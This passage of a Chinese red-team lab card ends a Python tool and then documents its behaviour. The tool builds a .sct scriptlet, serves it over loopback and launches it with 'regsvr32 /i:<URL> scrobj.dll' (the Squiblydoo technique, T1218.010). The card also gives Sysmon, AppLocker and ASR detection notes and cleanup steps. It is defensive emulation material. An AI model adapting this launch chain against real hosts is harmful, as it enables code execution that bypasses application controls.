    """生成并校验 .sct 后写入 sct_file；拒绝覆盖已存在文件，除非 --force。"""
    text = build_sct(cfg)
    validate_sct_text(text, cfg)
    data = text.encode("utf-8")
    if len(data) > MAX_SCT_BYTES:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "sct 超过 64 KiB 上限")
    # 已存在目标未显式 --force 时拒绝，避免覆盖用户现有文件
    if os.path.exists(cfg.sct_file) and not opts.force:
        raise CheckError(EXIT_ARG, "E_ARG", "目标 sct 已存在；如需覆盖请加 --force")
    try:
        parent = os.path.dirname(cfg.sct_file)
        # 相对路径仅有父目录名时才创建，"." 与空串表示当前目录
        if parent not in ("", "."):
            os.makedirs(parent, exist_ok=True)
        with open(cfg.sct_file, "wb") as handle:
            handle.write(data)
    except PermissionError as exc:
        raise CheckError(EXIT_PERM, "E_PERM", "写入 sct 文件被拒") from exc
    except OSError as exc:
        raise CheckError(EXIT_INTERNAL, "E_INTERNAL", "写入 sct 文件失败") from exc
    emit_log("INFO", "sct.written", EXIT_OK,
             f"sct written: mode={cfg.mode} bytes={len(data)}")
    return data

def execute(cfg: Config, opts: CliOptions) -> int:
    """按动作开关编排：自检、对照表、写出 .sct、回环服务与 regsvr32 启动。"""
    # 动作顺序固定为自检 → 对照表 → 写文件 → 启动服务 → 启动 regsvr32 → 等待请求
    actions = [name for name in ("selftest", "write", "serve", "launch", "table")
               if getattr(opts, name)]
    if not actions:
        # 未指定任何动作时默认只做离线自检，不写文件、不监听
        opts.selftest = True
        actions = ["selftest"]
    if "launch" in actions and sys.platform != "win32":
        raise CheckError(EXIT_ARG, "E_ARG", "--launch 仅支持 Windows")
    if "serve" in actions and cfg.mode != "remote":
        raise CheckError(EXIT_ARG, "E_ARG", "--serve 仅用于 remote 模式")
    result = EXIT_OK
    if opts.table:
        # 打印 LOLBIN 对照表到 stdout；不读写文件、不启动进程
        print(render_lolbin_table())
        emit_log("INFO", "table.printed", EXIT_OK, "lolbin compare table printed")
    if opts.selftest:
        result = run_selftest(cfg)
    sct_bytes: bytes | None = None
    if opts.write:
        sct_bytes = write_sct_file(cfg, opts)
    if opts.serve or opts.launch:
        # 服务与启动共用同一份已校验 .sct；未 --write 时只在内存生成，不落盘
        if sct_bytes is None:
            text = build_sct(cfg)
            validate_sct_text(text, cfg)
            sct_bytes = text.encode("utf-8")
    server_bundle: tuple[LabSctServer, threading.Thread, LabServerState] | None = None
    try:
        if opts.serve:
            server_bundle = start_lab_server(cfg, sct_bytes or b"")
        if opts.launch:
            # 启动 regsvr32；策略拦截、代理拦截或超时在 finally 中先停服务再抛出
            result = launch_regsvr32(cfg, cfg.mode, opts.timeout_seconds)
        if opts.serve and server_bundle is not None:
            # 带 --launch 且 --max-requests 0 时不阻塞等待，请求计数仅作日志参考
            if not (opts.launch and opts.max_requests == 0):
                wait_lab_requests(server_bundle[2], opts.max_requests, opts.timeout_seconds)
    finally:
        if server_bundle is not None:
            # 无论启动成功、失败还是超时，都停止回环服务并释放端口
            stop_lab_server(*server_bundle)
    return result

def main(argv: list[str]) -> int:
    """程序入口：解析参数、加载配置并执行动作；统一把异常转为 D02 退出码。"""
    try:
        opts = parse_args(argv)
        # --help 只打印用法，不读配置、不触发任何文件或网络操作
        if opts.help:
            print(USAGE)
            return EXIT_OK
        # 先完成四层配置合并与校验，再按动作开关执行
        cfg = load_runtime_config(opts)
        return execute(cfg, opts)
    except CheckError as exc:
        # 受控错误按自带退出码与短码输出 fatal，不打印配置原文与凭据
        emit_log("ERROR", "fatal", exc.code, "aborted", err=f"{exc.short}: {exc.detail}")
        return exc.code
    except KeyboardInterrupt:
        # 交互中断（如持续回环服务）按正常停止处理
        emit_log("INFO", "interrupted", EXIT_OK, "interrupted by user")
        return EXIT_OK
    except Exception as exc:
        # 未预期异常只记异常类名，按 E_INTERNAL(2) 兜底，不输出异常正文
        emit_log("ERROR", "fatal", EXIT_INTERNAL, "aborted: unexpected exception",
                 err=exc.__class__.__name__)
        return EXIT_INTERNAL

if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
```

条件：见卡头前提；`--write` 需要可写目录，覆盖已有文件必须显式 `--force`；`--serve` 仅 `remote` 模式；`--help` 不解析配置也不要求 `regsvr32.exe`；`--serve --launch --mode remote` 在默认 `--max-requests 1` 下对应一次 `GET /<FILE>.sct`，本地模式通常 0 次请求；`CheckError` 退出码只取 0–4，`KeyboardInterrupt` 只在交互终端按 Ctrl+C 时出现，脚本化调用不会触发。
检测/噪声：`--write` 产生 `<SCT_FILE>` 文件创建/写入（Sysmon 11 可观察）；`--serve` 产生回环监听与 HTTP 请求日志；`--launch` 产生 `regsvr32.exe` 进程创建、可选出站连接及随后的测试子进程；`--table` 只写 `stdout`；`main` 自身不产生系统事件，成功路径仅程序自产 JSON Lines 与 `stdout` 输出，失败路径写 `fatal` 日志（含短码与原因，不含配置正文、`.sct` 正文与凭据）；各动作日志仅记配置摘要、文件字节数、请求行与进程退出状态。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不读配置、不写文件、不启动进程 | 0 | `E_OK` |
| `--selftest`（默认） | 生成并校验 `.sct`、验证转义与 6 类篡改拒绝、校验 6 行对照表、两种命令行、失败码映射、15 组非法配置与 GUID/端口分支；`stdout` 输出 `self-check ok: lolbins=6 ... writes=0 network=0` | 0 | `E_OK`（`selftest.begin`/`selfcheck.ok`） |
| `--table` | 打印 6 行 LOLBIN 对照 Markdown 表到 `stdout`，不读写 `.sct`、不监听 | 0 | `E_OK`（`table.printed`） |
| `--write [--mode remote 或 local]` | 生成并校验 `<SCT_FILE>`，必要时创建父目录，记字节数；已存在未加 `--force` 时拒绝 | 0 或 1 | `E_OK`（`sct.written`）；覆盖拒绝 `E_ARG` |
| `--serve --mode remote --max-requests 1` | 绑定 `<LISTEN_HOST>:<LOCAL_PORT>`，提供 `GET /<FILE>.sct`（`text/xml`）与 `HEAD`，收满 1 个请求后停止；其他路径 404、其他方法 405 | 0 | `E_OK`（`server.listen`/`http.request`/`server.stop`） |
| `--serve --launch --mode remote`（Windows） | 先起回环服务，启动 `regsvr32.exe /s /n /u /i:"<SCT_URL>" scrobj.dll`；`regsvr32.exe` 请求 `/lab.sct` 后加载 `scrobj.dll` 并执行测试命令；若服务收满 `--max-requests` 则成功等待 | 0 | `E_OK`（`launch.cmd`/`launch.exit`/`http.request`） |
| `--launch --mode local`（Windows） | 启动 `regsvr32.exe /s /i:"<SCT_FILE>" scrobj.dll`，不要求网络；文件不存在时启动前拒绝 | 0 或 1 | `E_OK`；缺失 `E_NOT_FOUND` |
| `scrobj.dll` 被 AppLocker/ASR 阻止（创建进程阶段） | `CreateProcess` 返回 WinError 1260；程序记 `launch.blocked` 并停止服务 | 4 | `E_PERM`（`launch.blocked`） |
| `scrobj.dll` 被 AppLocker/DLL 规则/ASR 阻止（加载或执行阶段） | `regsvr32.exe` 已启动但返回非 0（常见 `0x80070005`、`0x80040154`、`0x80004005`）；程序记 `launch.exit` 并映射退出码 | 4 / 3 / 2 | `E_PERM` / `E_VERIFY` / `E_NET` |
| `/i:` URL 被代理拦截或拉取失败 | `regsvr32.exe` 返回 `0x80004005`；程序映射退出码 2，`launch.exit` 的 `msg`/`err` 保留 `hresult=0x80004005` 并提示代理拦截或 scriptlet 失败；回环服务可能收不到请求 | 2 | `E_NET`（或 `E_TIMEOUT`） |
| `regsvr32.exe` 进程等待超过 `--timeout` | 终止 `regsvr32.exe`，记 `launch.timeout`；若同时 `--serve`，`finally` 停止服务 | 2 | `E_TIMEOUT` |
| 回环服务在 `--timeout` 内未收满请求 | 记 `server.timeout`，停止服务并退出 | 2 | `E_TIMEOUT` |
| `regsvr32.exe` 不在 PATH | 启动前按 `E_NOT_FOUND` 拒绝，不启动进程；若同时 `--serve` 则停服务 | 1 | `E_NOT_FOUND` |
| 回环端口被占用或绑定被拒 | 不进入等待，记 `fatal` | 4 | `E_PERM` |
| 显式 `--config` 不存在/是目录 | 不继续合并，退出 1 | 1 | `E_ARG` |
| 配置 JSON 语法错误、BOM、非 UTF-8、重复键、`NaN`/`Infinity`、顶层非对象、空文件、超 1 MiB | 文件层拒绝 | 3 | `E_JSON` |
| 配置字段类型不符、`CSKF_LOCAL_PORT` 非数字 | 合并层拒绝 | 3 | `E_VERIFY` |
| `sct_file` 非 `.sct`、`sct_url` 非本地 `http`/末段文件名不一致/主机或端口不等于 `c2_host`/`local_port`、`guid` 非 8-4-4-4-12、命令含 `<`/`]]>`、主机非本地、枚举非法、`--serve` 非 `remote`、非 Windows `--launch`、覆盖未加 `--force` | 参数或校验失败 | 1 | `E_ARG` |
| 模板被篡改（GUID/语言/调用/缺 CDATA/畸形 XML/`DOCTYPE`/残留占位符） | 静态校验拒绝，不写盘不启动 | 3 | `E_VERIFY` |

## 对应检测观测

以下观测点按库内 Sysmon 模块化配置（`include_squiblydoo.xml`、`include_living_off_the_land.xml`、`include_microsoft_cmstp.xml`）、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md) 与公开 ATT&CK 编号整理；本卡只做文档核对，未在实机采集事件，事件号与字段名以目标 Windows 版本与 Sysmon manifest 为准，规则名与阈值**写卡时未在目标机核对**。

- **进程创建与命令行（首要线索）**：Sysmon 事件 1（`ProcessCreate`）与 Security 4688（需启用命令行审计）记录 `Image`、`CommandLine`、`ParentImage`、`ParentCommandLine`、`Hashes`。特征：`Image` 以 `\regsvr32.exe` 结尾且 `CommandLine` 同时含 `/i:`、`scrobj.dll` 与 `http://`/`https://`（远程），或同时含 `/i:`、`.sct` 路径与 `scrobj.dll`（本地）；`ParentImage` 为文档宿主或浏览器（`WINWORD.EXE`、`EXCEL.EXE`、`OUTLOOK.EXE`、`chrome.exe`、`msedge.exe`、`explorer.exe`）而子进程为 `regsvr32.exe`；`regsvr32.exe` 随后创建 `cmd.exe`、`powershell.exe`、`wscript.exe`、`cscript.exe` 等子进程（本卡自编 `.sct` 中 `WScript.Shell.Run("<COMMAND>",0,false)` 会产生该父子关系，`0` 隐藏窗口不改变父进程记录）。误报来源：安装程序以 `regsvr32.exe /s <DLL>` 注册合法 COM 组件、部分业务脚本用 `/i:` 调用本地自建 scriptlet；应记录完整命令行与父进程，不只按进程名封禁。库内 [include_living_off_the_land.xml](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/1_process_creation/include_living_off_the_land.xml) 第 265 行附近已按 `OriginalFileName=regsvr32.exe` 标注 `T1218.010`，实际部署时需自行收紧到 `/i:` + `scrobj.dll` 组合以降低噪声。
- **网络连接与 DNS**：远程模式由 `regsvr32.exe` 自身发起出站连接，Sysmon 事件 3（`NetworkConnect`）记录 `Image`、`DestinationIp`、`DestinationPort`、`Protocol`，事件 22（`DNSEvent`）记录解析域名与查询结果；代理/防火墙日志可补足完整 URL、响应状态与拦截记录。回环靶场下目标为 `127.0.0.1:<LOCAL_PORT>`，`DestinationIp` 指向公网或非常规内网地址、非业务端口且进程为 `regsvr32.exe`/`scrobj.dll` 载入时更可疑；代理拦截 `/i:` URL 时通常看不到本机 3/22 成功连接或目标 IP 连接被重置，需查代理拒绝日志与进程返回的 `0x80004005` 互证。误报：带远程 `.sct` 的企业内网工具与更新组件。
- **模块加载与内存特征**：Sysmon 事件 7（`ImageLoad`）记录 `ImageLoaded`、`OriginalFileName`、`Signed`、`Hashes`；库内 [include_squiblydoo.xml](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/7_image_load/include_squiblydoo.xml) 以 `ImageLoaded` 以 `scrobj.dll` 结尾或 `OriginalFileName=scrobj.dll` 命中 `T1218.010`。`scrobj.dll` 加载后通常伴随 `jscript.dll`/`jscript9.dll`、`mshtml.dll`、`urlmon.dll`/`wininet.dll` 等模块；内存扫描（YARA/EDR 内存特征）可见 `.sct` 的 `<scriptlet>`/`<registration` XML 片段、`WScript.Shell`、`Run(` 与自编命令字符串。`scrobj.dll` 可能已在 `regsvr32.exe` 启动早期或停用后按需加载，模块列表与内存特征噪声较高，需与进程命令行、网络连接和时间线对齐；本卡本地模式 `--launch` 主要产生 Sysmon 1 与 7、无 3/22。
- **代理、防火墙与 DNS 侧**：远程 `--serve --launch` 若经企业代理，代理日志记录 `GET http://<C2_HOST>:<LOCAL_PORT>/<FILE>.sct`、状态码、响应字节与 User-Agent；本卡回环服务 `http.request` 日志用于对照"终端是否真的取到 `.sct`"。代理返回拦截页或 403/407 时 `regsvr32.exe` 常以 `0x80004005` 退出且回环服务无请求；此时与 `launch.exit` 日志、Sysmon 1 同时间线核对可区分"策略阻止加载 `scrobj.dll`"与"网络路径被代理拦截"。
- **AppLocker、WDAC 与 ASR 事件**：`Microsoft-Windows-AppLocker/EXE and DLL` 事件 8004（被规则拒绝）与 8002（被规则允许）记录 `RuleName`、`PolicyName`、`FileHash`、`FilePath` 等字段；拒绝 `regsvr32.exe` 时进程未创建（WinError 1260，本卡记 `launch.blocked`），拒绝 `scrobj.dll` 时进程存在但加载失败、返回非 0 HRESULT（本卡记 `launch.exit`）。Windows Defender 攻击面减少（ASR）规则与脚本扫描、AMSI 记录（Defender 1116/1117 或 EDR 告警）属于 scriptlet/JScript 执行阶段线索；ASR 规则 GUID、名称与事件字段随版本变化，**写卡时未在目标机核对**；检测时把事件 8004、ASR 告警、Sysmon 1 与 7 放在同一时间线，缺少 8004 不代表未拦截。
- **子进程与测试标记**：成功执行 `.sct` 后，`<COMMAND>` 的默认测试命令会创建 `cmd.exe` 并写出 `%TEMP%\cskf-regsvr32-marker.txt`；Sysmon 11（`FileCreate`）可观察标记文件，Sysmon 1 可观察 `cmd.exe` 的父进程为 `regsvr32.exe`（`WScript.Shell.Run` 隐藏窗口不改变进程审计关系）。真实环境中的后续行为可能完全不同，本卡只以自编标记验证链路；若是本地 `--mode local`，同样用该标记与 `scrobj.dll` 加载事件验证，而非只看 `regsvr32.exe` 是否退出 0（`/s` 下退出码可能随版本与 scriptlet 返回项变化）。
- **LOLBIN 横向观测**：同类系统二进制代理执行的进程与模块侧线索可并列布防——`cmstp.exe /s <INF_FILE>`（库内 [include_microsoft_cmstp.xml](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/1_process_creation/include_microsoft_cmstp.xml)）、`mshta.exe`（HTA 场景见 [HTA应用启动链.md](HTA应用启动链.md)）、`rundll32.exe` 命令行含 `javascript:`/`mshtml`/`RunHTMLApplication`、`hh.exe` 打开下载或临时目录 `.chm`、`msiexec.exe` 以 `/i` 指向 http(s) URL 并建立出站连接；Sysmon 1 的 `OriginalFileName` 规则可覆盖多数 LOLBIN，具体规则名与阈值**写卡时回填**。
- **ATT&CK 回填**：`T1218.010`（System Binary Proxy Execution: Regsvr32，<https://attack.mitre.org/techniques/T1218.010/>）对应本卡 `regsvr32.exe` + `scrobj.dll` 调用链；父技术 `T1218`（System Binary Proxy Execution，<https://attack.mitre.org/techniques/T1218/>）对应 table 中 5 个同类 LOLBIN 的共用技术描述；各子技术编号见对照表（`T1218.001`、`T1218.003`、`T1218.005`、`T1218.007`、`T1218.011`）。库内该卡专属检测规则映射条目与规则名**写卡时回填**。

## 清理与回滚

- 删除测试文件：删除 `--write` 生成的 `<SCT_FILE>` 及其父目录 `out`（若为空且由本程序创建）；程序只在内存提供 `/<FILE>.sct`，`--serve` 不另写文件；删除默认测试命令生成的 `%TEMP%\cskf-regsvr32-marker.txt`（仅在确认是本卡自编测试产生时）。核对目录中不残留 `lab.sct`、`verify.jsonl` 或临时 `cskf.json`。
- 清理测试子进程：`--launch` 启动的 `regsvr32.exe` 完成 scriptlet 后通常自行退出；若 `--timeout` 终止了 `regsvr32.exe`，检查并结束它启动的测试 `cmd.exe`（按命令行中的 `cskf-lab-marker` 或自编测试命令识别），核对无残留 `regsvr32.exe` 进程（`Get-Process regsvr32 -ErrorAction SilentlyContinue` 应为空或仅用户自己的合法进程）。
- 删除测试产物与日志：删除 `__pycache__`、`regsvr32_chain_check.pyc`、重定向的 `stderr` 日志（如 `verify.jsonl`）与临时 `cskf.json`；核对仓库中只保留本卡 Markdown，无 `.sct`、二进制、日志或配置残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_SCT_FILE`、`CSKF_SCT_URL`、`CSKF_GUID`、`CSKF_COMMAND`、`CSKF_C2_HOST`、`CSKF_LISTEN_HOST`、`CSKF_LOCAL_PORT`、`CSKF_MODE`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_SCT_FILE CSKF_SCT_URL CSKF_GUID CSKF_COMMAND CSKF_C2_HOST CSKF_LISTEN_HOST CSKF_LOCAL_PORT CSKF_MODE CSKF_LOG_LEVEL`）；若为验证临时启用 Sysmon、AppLocker 审计、ASR 规则或脚本块日志，用备份配置恢复并删除采集到的 `.evtx`/`.etl` 副本，复验 `Get-ChildItem Env:CSKF_*` 为空且事件采集与策略配置与测试前一致。
- 回环服务清理：`--serve` 正常退出或 Ctrl+C 时由 `finally` 调用 `stop_lab_server` 关闭监听；若进程被强制结束，核对 `<LOCAL_PORT>` 无残留监听（`netstat -ano | findstr :<LOCAL_PORT>` 为空），必要时结束异常残留的 Python 测试进程。
- 若在隔离虚拟机内临时修改过 AppLocker/WDAC/ASR 测试策略或代理设置，恢复虚拟机快照或按策略导出文件与代理配置备份还原，并复验 `regsvr32.exe`、`scrobj.dll` 在测试前策略下可/不可启动的基线一致；不要在生产终端为验证而关闭安全策略。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-177 需求行与交付约定；本次按限制只写卡文件，未改 README 与交接表）、[代码卡 README](../README.md)（`scripts/` 目录用途与相邻卡索引）。
- [Sysmon 模块化配置 include_squiblydoo.xml](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/7_image_load/include_squiblydoo.xml)（`ImageLoaded`/`OriginalFileName` 为 `scrobj.dll`、标注 `T1218.010`）、[include_living_off_the_land.xml](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/1_process_creation/include_living_off_the_land.xml)（第 260–281 行附近的 LOLBIN 进程/父进程规则与 ATT&CK 注释）、[include_microsoft_cmstp.xml](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/1_process_creation/include_microsoft_cmstp.xml)（CMSTP 进程规则）；以上均为静态阅读与文档核对，未执行其中配置。
- [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)：事件字段、规则方向与 ATT&CK 编号对照。
- [HTA 应用启动链（R-C2X-175）](HTA应用启动链.md)：同目录相邻代码卡，`mshta.exe` 对照行的模板、Zone.Identifier 与 AMSI 观测细节可互为参考。

### 官方文档与上游出处（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| regsvr32 | Microsoft Learn（Windows Server 命令参考） | <https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/regsvr32> | 在线页；参数 `/s`、`/n`、`/u`、`/i:` 语义以该页与对应 Windows 版本实测为准 | 文档 CC BY 4.0（按微软文档站点条款） |
| Windows Script Components / scriptlet 与 `scrobj.dll` 机制 | Microsoft Learn（存档文档） | 写卡时未联网核对具体页面 URL，待核实（检索 `Windows Script Components`、`scriptlet`、`scrobj.dll`、`DllInstall`） | 在线页；`.sct` 的 `scriptlet`/`registration`/`script` 结构与 `DllInstall` 调用路径 | 文档 CC BY 4.0（按微软文档站点条款） |
| AppLocker 策略与事件 8002/8004 | Microsoft Learn（Windows 安全文档） | <https://learn.microsoft.com/en-us/windows/security/application-control/app-control-for-business/applocker/applocker-policies> | 在线页；事件字段与规则名以目标系统版本为准 | 文档 CC BY 4.0（按微软文档站点条款） |
| Attack surface reduction rules reference（ASR 规则） | Microsoft Learn（Defender for Endpoint 文档） | 写卡时未联网核对具体页面 URL，待核实（检索 `attack surface reduction rules reference`） | 在线页；规则 GUID、名称与拦截行为随版本变化 | 文档 CC BY 4.0（按微软文档站点条款） |
| Sysmon | Microsoft Sysinternals | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 在线页；事件 1/3/7/11/22 字段以目标机器 Sysmon 版本 manifest 为准 | Sysinternals 软件许可与文档条款 |
| MITRE ATT&CK：T1218 System Binary Proxy Execution；T1218.001 Compiled HTML File；T1218.003 CMSTP；T1218.005 Mshta；T1218.007 Msiexec；T1218.010 Regsvr32；T1218.011 Rundll32 | The MITRE Corporation | <https://attack.mitre.org/techniques/T1218/> 及各子技术页面 | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |
| Windows 10/11 与 Python 版本说明 | Microsoft；Python Software Foundation | <https://www.microsoft.com/windows> ；<https://www.python.org/downloads/> | Windows 10/11 x64 自带 `regsvr32.exe` 与 `scrobj.dll`；Python 3.11+（按 D02 第 8 节基线） | 官方文档与工具许可见对应页面 |

### 许可

本文与所附 Python 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、命令与参数、COM/GUID 示例、事件编号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；未复制上游文档正文、未并入第三方源码。文中不包含真实 C2 地址、公网 IP、令牌、凭据、密钥与真实恶意代码，示例文件、命令、GUID、时间戳与字节数均为自编或虚构。

取得日期：2026-12-23。
